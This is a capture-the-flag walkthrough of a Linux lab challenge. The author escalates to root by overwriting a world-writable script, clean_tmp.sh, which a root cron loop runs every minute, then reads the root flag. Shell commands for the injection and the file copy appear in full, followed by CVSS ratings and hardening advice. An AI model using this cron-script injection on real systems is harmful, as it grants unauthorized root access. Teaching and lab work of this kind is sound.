

<br>

<div align="center">
  <h1>⏰ Level 26: Scheduled Task PrivEsc Walkthrough ⏰</h1>
  <p><b>Platform:</b> Pentest Garage | <b>Category:</b> Linux Intermediate | <b>Difficulty:</b> Medium | <b>Points:</b> 150</p>
  <p><i>Date Completed: 23 October 2026</i></p>

[![Platform - Pentest Garage](https://img.shields.io/badge/Platform-Pentest%20Garage-blue?style=flat-square&logo=hackthebox)](https://pentestgarage.com)
[![Category - Linux Intermediate](https://img.shields.io/badge/Category-Linux%20Intermediate-orange?style=flat-square&logo=linux)](../../README.md)
[![Difficulty - Medium](https://img.shields.io/badge/Difficulty-Medium%20(150%20pts)-yellow?style=flat-square)](./README.md)
[![MITRE ATT&CK](https://img.shields.io/badge/MITRE%20ATT%26CK-T1053%20%7C%20T1574%20%7C%20T1005-red?style=flat-square)](https://attack.mitre.org/)
</div>

---

## 🎯 Target & Mission Objective
> **Investigate an automated enterprise system health check daemon that executes every minute under the root account. Perform Linux service enumeration, analyze the parent daemon routine (`/opt/sysmonitor/monitor.sh`), detect weakly-permissioned auxiliary tasks (`/opt/sysmonitor/tasks/clean_tmp.sh`), inject an arbitrary shell payload, and escalate privileges to capture `/root/flag.txt`.**

- **Target Container:** `ctf-amar2244-level-26-scheduled-task-p-cd9ccc92.challenges.pentestgarage.com`
- **Access Interface:** Web TTYD Terminal (`http://...:80`)
- **Primary Attack Vector:** Insecure Cron/Scheduled Task Permissions & Script Injection (Privilege Escalation to Root)

<div align="center">
  <img src="/images/walkthroughs/level-26-scheduled-task-privesc/Screenshot_2026-10-23_02-22-41.png" alt="Pentest Garage Level 26 Scheduled Task PrivEsc challenge briefing" width="750px">
  <br><i>Figure 1: Pentest Garage portal challenge overview for Level 26: Scheduled Task PrivEsc (Medium, 150 pts).</i>
</div>

<br>

---

## 🛠️ Tools & Technologies Used
| Tool | Purpose in Challenge |
| :--- | :--- |
| **Linux Terminal** | Command line environment for target reconnaissance and shell payload delivery. |
| **`find` command** | Locating root-owned shell and python scripts across the system file hierarchy. |
| **`ls` (with `-ld` & `-l`)** | Auditing file ownership, permission bits, and directory access controls. |
| **`cat` / `tail`** | Inspecting daemon source code and monitoring real-time scheduled execution logs. |
| **Bash Here-Doc (`cat << 'EOF'`)** | Injecting custom arbitrary command execution payloads into world-writable scripts. |

<br>

---

## 🗺️ MITRE ATT&CK® Enterprise Mapping
| Tactic | Technique ID | Technique Name | Description in Challenge |
| :--- | :--- | :--- | :--- |
| **Execution / Persistence** | `T1053.003` | Scheduled Task/Job: Cron | Abusing an automated root-level maintenance daemon running every minute. |
| **Discovery** | `T1083` | File and Directory Discovery | Locating daemon scripts in `/opt/sysmonitor` and inspecting auxiliary task directories. |
| **Privilege Escalation** | `T1574.009` | Hijack Execution Flow: Path Interception by Unquoted Path / Insecure File Permissions | Modifying world-writable auxiliary script (`clean_tmp.sh`) executed by a root process. |
| **Collection** | `T1005` | Data from Local System | Exfiltrating protected `/root/flag.txt` into a readable `/tmp/` staging file. |

<br>

---

## 🔍 1. Initial Reconnaissance & Script Enumeration

Connecting to the challenge terminal grants initial access as the unprivileged user `student`. We begin by listing our current directory and reading `README.txt`:

```bash
ls
cat README.txt
```

**Briefing Output:**
```text
==============================================================
Level 26: Background System Tasks
==============================================================
You have gained initial access as an unprivileged user ('student').
The system administrator claims that root maintenance and health audits
are completely secure.

Investigate the system background activities, find the security hole,
and obtain the root flag in /root/flag.txt.
==============================================================
```

<div align="center">
  <img src="/images/walkthroughs/level-26-scheduled-task-privesc/Screenshot_2026-10-23_02-24-11.png" alt="Terminal session displaying README.txt briefing for Level 26" width="750px">
  <br><i>Figure 2: Reviewing the challenge objective and background task briefing in README.txt.</i>
</div>

<br>

### 🔎 Locating Custom Administrative Scripts
To identify background maintenance scripts, we search for root-owned shell and Python scripts across the filesystem:

```bash
find / -type f \( -name "*.sh" -o -name "*.py" \) -user root -readable 2>/dev/null
```

**Output:**
```text
/etc/init.d/hwclock.sh
/etc/profile.d/01-locale-fix.sh
/etc/profile.d/gawk.sh
/etc/python3.10/sitecustomize.py
/opt/sysmonitor/monitor.sh
/usr/lib/init/vars.sh
...
```

Among the standard system scripts, `/opt/sysmonitor/monitor.sh` stands out as a non-standard custom application.

<div align="center">
  <img src="/images/walkthroughs/level-26-scheduled-task-privesc/Screenshot_2026-10-23_02-33-06.png" alt="find command locating /opt/sysmonitor/monitor.sh" width="750px">
  <br><i>Figure 3: Using find to uncover root-owned shell scripts, revealing /opt/sysmonitor/monitor.sh.</i>
</div>

<br>

---

## ⚡ 2. Code Auditing & Weak Permissions Discovery

### 📜 Analyzing `/opt/sysmonitor/monitor.sh`
We inspect the contents of the monitoring script:

```bash
cat /opt/sysmonitor/monitor.sh
```

**Script Content:**
```bash
#!/bin/bash
# Enterprise System Health Check Daemon
LOGFILE="/var/log/sysmonitor/health.log"
echo "[$(date)] Starting health check..." >> "$LOGFILE"

# Execute pre-checks and cleanup tasks if present
for task in /opt/sysmonitor/tasks/*.sh; do
  if [ -x "$task" ]; then
    /bin/bash "$task" >> "$LOGFILE" 2>&1
  fi
done

echo "[$(date)] Health check completed." >> "$LOGFILE"
```

<div align="center">
  <img src="/images/walkthroughs/level-26-scheduled-task-privesc/Screenshot_2026-10-23_02-42-14.png" alt="Inspecting source code of /opt/sysmonitor/monitor.sh" width="750px">
  <br><i>Figure 4: Code review of monitor.sh reveals an automated wildcard execution loop over /opt/sysmonitor/tasks/*.sh.</i>
</div>

<br>

### ⚠️ Vulnerability Identification: Insecure Task Execution
Notice the critical flaw in the execution loop:
```bash
for task in /opt/sysmonitor/tasks/*.sh; do
  if [ -x "$task" ]; then
    /bin/bash "$task" >> "$LOGFILE" 2>&1
  fi
done
```
The script iterates through any `.sh` file inside `/opt/sysmonitor/tasks/` and executes it using `/bin/bash` with the privileges of whichever user invoked `monitor.sh` (which the challenge briefing indicates is `root`).

---

### 🛡️ Auditing Permissions
We inspect our identity and check directory permissions across `/opt/sysmonitor`:

```bash
id
ls -ld /opt /opt/sysmonitor /opt/sysmonitor/tasks
ls -l /opt/sysmonitor/monitor.sh
```

**Permissions Output:**
```text
uid=1000(student) gid=1000(student) groups=1000(student)
drwxr-xr-x. 1 root root 24 Oct 23 06:22 /opt
drwxr-xr-x. 3 root root 37 Oct 23 06:22 /opt/sysmonitor
drwxr-xr-x. 2 root root 26 Oct 23 06:22 /opt/sysmonitor/tasks
-rwxr-xr-x. 1 root root 384 Oct 23 06:22 /opt/sysmonitor/monitor.sh
```

Next, we audit the files located inside `/opt/sysmonitor/tasks`:

```bash
find /opt/sysmonitor/tasks -maxdepth 2 -type f -name '*.sh' -exec ls -l {} \;
cd /opt/sysmonitor/tasks
ls
cat clean_tmp.sh
```

**Task Inspection Output:**
```text
-rwxrwxrwx. 1 student student 124 Oct 23 06:22 /opt/sysmonitor/tasks/clean_tmp.sh
```

```bash
#!/bin/bash
# Temporary directory garbage collection
find /tmp -type f -name "*.tmp" -mmin +120 -delete 2>/dev/null || true
```

<div align="center">
  <img src="/images/walkthroughs/level-26-scheduled-task-privesc/Screenshot_2026-10-23_02-45-48.png" alt="Checking permissions of /opt/sysmonitor directories and monitor.sh" width="750px">
  <br><i>Figure 5: Inspecting user id and directory permissions for /opt/sysmonitor and /opt/sysmonitor/tasks.</i>
</div>

<br>

<div align="center">
  <img src="/images/walkthroughs/level-26-scheduled-task-privesc/Screenshot_2026-10-23_02-51-32.png" alt="Auditing permissions of clean_tmp.sh showing world-writable mode 777" width="750px">
  <br><i>Figure 6: Discovering clean_tmp.sh is owned by student and world-writable (-rwxrwxrwx).</i>
</div>

<br>

**Key Vulnerability:**
`/opt/sysmonitor/tasks/clean_tmp.sh` has `777` permissions (`-rwxrwxrwx`) and is owned by `student:student`. This allows any local unprivileged user to overwrite its contents with arbitrary commands.

<br>

---

## ⚡ 3. Verifying Root Execution Context

Before injecting our final exploit, we verify that `clean_tmp.sh` is actively triggered by root on a recurring schedule. We inject a benign test command:

```bash
echo 'id > /tmp/sysmonitor_check.txt' >> /opt/sysmonitor/tasks/clean_tmp.sh
```

After waiting for the cron cycle, we inspect the generated output and monitor `/var/log/sysmonitor/health.log`:

```bash
cat /tmp/sysmonitor_check.txt
tail -n 30 /var/log/sysmonitor/health.log
```

**Output:**
```text
uid=0(root) gid=0(root) groups=0(root)
```
```text
[Fri Oct 23 07:05:01 UTC 2026] Starting health check...
[Fri Oct 23 07:05:01 UTC 2026] Health check completed.
[Fri Oct 23 07:06:01 UTC 2026] Starting health check...
[Fri Oct 23 07:06:01 UTC 2026] Health check completed.
```

The log confirms that `monitor.sh` runs reliably every minute at `:01` seconds under full root privileges (`uid=0`).

<div align="center">
  <img src="/images/walkthroughs/level-26-scheduled-task-privesc/Screenshot_2026-10-23_03-09-19.png" alt="Verifying execution context as uid=0(root) and cron timing in health.log" width="750px">
  <br><i>Figure 7: Output verifying that clean_tmp.sh executes as root every minute on the minute.</i>
</div>

<br>

---

## 🚀 4. Exploitation & Flag Capture

With root code execution confirmed, we overwrite `/opt/sysmonitor/tasks/clean_tmp.sh` with a payload designed to copy `/root/flag.txt` to `/tmp/sysmonitor_flag.txt` and assign it world-readable permissions (`644`):

```bash
cat > /opt/sysmonitor/tasks/clean_tmp.sh << 'EOF'
#!/bin/bash
cat /root/flag.txt > /tmp/sysmonitor_flag.txt
chmod 644 /tmp/sysmonitor_flag.txt
EOF
```

We wait up to 60 seconds for the scheduled task to trigger. Once the next cron cycle completes, we read the exfiltrated flag file:

```bash
cat /tmp/sysmonitor_flag.txt
```

**Flag Output:**
```text
CTF{MIp3TFIXY4UHkaOeydmepSLoq}
```

<div align="center">
  <img src="/images/walkthroughs/level-26-scheduled-task-privesc/Screenshot_2026-10-23_03-10-17.png" alt="Overwriting clean_tmp.sh with payload and capturing the flag" width="750px">
  <br><i>Figure 8: Injecting the privilege escalation payload and successfully reading the exfiltrated root flag.</i>
</div>

<br>

---

## 🏁 5. Captured Flag

```text
CTF{MIp3TFIXY4UHkaOeydmepSLoq}
```

<br>

---

## 🛡️ 6. Vulnerability Risk Ratings & Defensive Hardening

### 📊 CVSS v3.1 Findings Matrix
| Finding | Severity | CVSS v3.1 Score | Vector String |
| :--- | :---: | :---: | :--- |
| **Insecure Permissions on Privileged Scheduled Scripts (`clean_tmp.sh`)** | 🔴 **High** | **7.8** | `CVSS:3.1/AV:L/AC:L/PR:L/UI:N/S:U/C:H/I:H/A:H` |
| **Unrestricted Execution of Wildcard Scripts (`/opt/sysmonitor/tasks/*.sh`)** | 🔴 **High** | **7.8** | `CVSS:3.1/AV:L/AC:L/PR:L/UI:N/S:U/C:H/I:H/A:H` |

<br>

<details>
<summary><b>Click to expand root cause analysis & secure implementation guide</b></summary>
<br>

### 📌 1. Vulnerability Root Cause
- **Overly Permissive File Access (Mode 777):** The auxiliary script `/opt/sysmonitor/tasks/clean_tmp.sh` was configured with `-rwxrwxrwx` permissions and owned by the standard `student` user. Any user with shell access could modify the script's instructions.
- **Privilege Boundary Inversion:** A root-level cron daemon executed arbitrary scripts from a directory containing user-writable files without verifying cryptographic integrity or strict root ownership.

---

### 🔒 2. Remediation & Hardening Strategies

#### A. Restrict Ownership and File Permissions
Ensure all scripts executed by root are strictly owned by `root:root` and restrict write permissions exclusively to the owner (`chmod 750` or `700`):

```bash
# Set strict root ownership
chown -R root:root /opt/sysmonitor

# Enforce secure permission bits
chmod 750 /opt/sysmonitor/monitor.sh
chmod 750 /opt/sysmonitor/tasks/*.sh
chmod 750 /opt/sysmonitor/tasks
```

#### B. Validate File Ownership Before Execution
In automated runner scripts, explicitly verify that each target script is owned by `root` and is not writable by others before executing:

```bash
# Secure execution check inside monitor.sh
for task in /opt/sysmonitor/tasks/*.sh; do
  [ -f "$task" ] || continue

  # Verify script is owned by root (UID 0) and not world-writable
  owner=$(stat -c '%u' "$task")
  perms=$(stat -c '%a' "$task")

  if [ "$owner" -eq 0 ] && [ $((perms & 002)) -eq 0 ]; then
    /bin/bash "$task" >> "$LOGFILE" 2>&1
  else
    echo "[SECURITY WARNING] Skipping untrusted task: $task" >> "$LOGFILE"
  fi
done
```

#### C. Avoid Wildcard Task Execution
Instead of dynamically evaluating all files matching `tasks/*.sh`, explicitly define trusted maintenance routines in an immutable configuration array or configuration file.

</details>

<br>

---

## 🧠 7. Key Learnings & Takeaways
- **Cron Jobs are High-Yield Privilege Escalation Targets:** Automated root jobs that invoke external scripts frequently present privilege escalation vectors if any referenced file or directory has weak write permissions.
- **Audit Auxiliary Dependencies:** Even if the primary daemon (`monitor.sh`) is root-owned and read-only, secondary scripts called within loops must be audited for weak permissions.
- **Two-Step Verification:** First testing root execution via a non-destructive check (`id > /tmp/check.txt`) and monitoring cron timing logs confirms viability before deploying the final payload.

---
<div align="center">
  <i>Walkthrough completed on 23 October 2026. Documented for Pentest Garage Portfolio.</i>
</div>
